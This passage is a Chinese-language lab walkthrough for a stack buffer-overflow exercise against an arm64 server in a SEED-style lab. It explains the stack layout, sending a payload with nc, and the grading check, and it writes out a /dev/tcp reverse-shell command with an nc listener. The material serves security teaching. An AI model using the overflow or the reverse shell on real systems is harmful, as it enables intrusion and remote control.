第 1 级服务器 `server-1` 在 `10.9.0.5`，端口 9090。在这一级，它会打印帧指针和缓冲区的地址作为提示。

1. 先给服务器发一条无害的消息，然后按 Ctrl-C 结束 `nc`：

   ```
   $ echo hello | nc 10.9.0.5 9090
   ^C
   ```

2. 读它的日志 `/var/log/seed/bof-server-1.log`。内容大致如下（你的数字会不同）：

   ```
   Got a connection from 10.9.0.1
   Starting stack
   Input size: 6
   Frame pointer (x29) inside foo():  0x0000fffffffff110
   Frame pointer (x29) inside bof():  0x0000fffffffff080
   Buffer's address inside bof():     0x0000fffffffff0a0
   ==== Returned Properly ====
   ```

缓冲区的地址在 `bof()` 的帧指针上方。返回地址保存在帧指针加 8 的位置，所以缓冲区位于 `bof()` 的返回地址上方。这和 x86、amd64 不同，在那里缓冲区位于返回地址下方。这也引出一个你必须回答的问题：溢出怎样才能改变返回地址？

服务器最多接收 517 个字节，足以让缓冲区溢出。你的任务是构造一个利用这一点的载荷，存进文件，然后发送它：

```
$ cat badfile | nc 10.9.0.5 9090
```

如果 `stack` 正常返回，日志里会有 `==== Returned Properly ====`。如果没有，`stack` 多半崩溃了。不管哪种情况，服务器都会继续接受连接。

### 运行你的命令

`~/lab/attack-code/exploit.py` 是一个框架，会把你的载荷写入 `badfile`。服务器用 `memcpy()` 复制你的输入，它遇到零字节不会停，所以你的载荷可以含有零。而且一定会含有：每个地址的最高两个字节都是零。

1. 在 `exploit.py` 里，替换标有 `Need to change` 的值。
2. 生成载荷，并发送给服务器：

   ```
   $ cd ~/lab/attack-code
   $ ./exploit.py                    # writes badfile
   $ cat badfile | nc 10.9.0.5 9090
   ```

3. 如果你的漏洞利用程序奏效，服务器会运行你 shellcode 里的命令，命令的输出会出现在服务器的日志里。证明你能让服务器运行你的命令。

### 反向 shell

运行一条固定的命令，并不是攻击者想要的。攻击者想要服务器上的 root shell，好输入任意命令。反向 shell 是远程机器上的一个 shell，它连回攻击者。它的输入、输出和错误都经过一条网络连接。在攻击者这端，由 `nc` 监听这条连接。

下面的命令启动一个反向 shell：

```
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

- `/bin/bash -i`：一个带提示符的交互式 shell
- `> /dev/tcp/10.9.0.1/9090`：它的输出（文件描述符 1）送往一条 TCP 连接，连到你的机器 `10.9.0.1` 的 9090 端口
- `0<&1`：它的输入（文件描述符 0）来自同一条连接
- `2>&1`：它的错误（文件描述符 2）也是

1. 在你的第二个终端里启动 `nc`：

   ```
   $ nc -nv -l 9090
   Listening on 0.0.0.0 9090
   ```

2. 把 shellcode 里的命令字符串改成反向 shell 命令，再发送一次载荷。
3. shell 启动后，`nc` 会打印 `Connection received on 10.9.0.5 ...`，之后你输入的内容都在服务器上运行。

> **Questions:** 缓冲区位于 `bof()` 的返回地址上方。那么，你的溢出是怎样改变返回地址的？把你的答案和[溢出如何夺取控制权](#concepts-how-an-overflow-takes-control)对照一下。

> **Check:** 检查通过的条件：服务器 1 的日志里出现你 shellcode 命令的输出（SEED 的 `(^_^) SUCCESS SUCCESS (^_^)`、`Hello 64` 或 `id` 的输出）；或者你的载荷在服务器 1 上启动的程序（例如反向 shell）仍在运行。如果你用反向 shell，点检查按钮时不要关掉它。
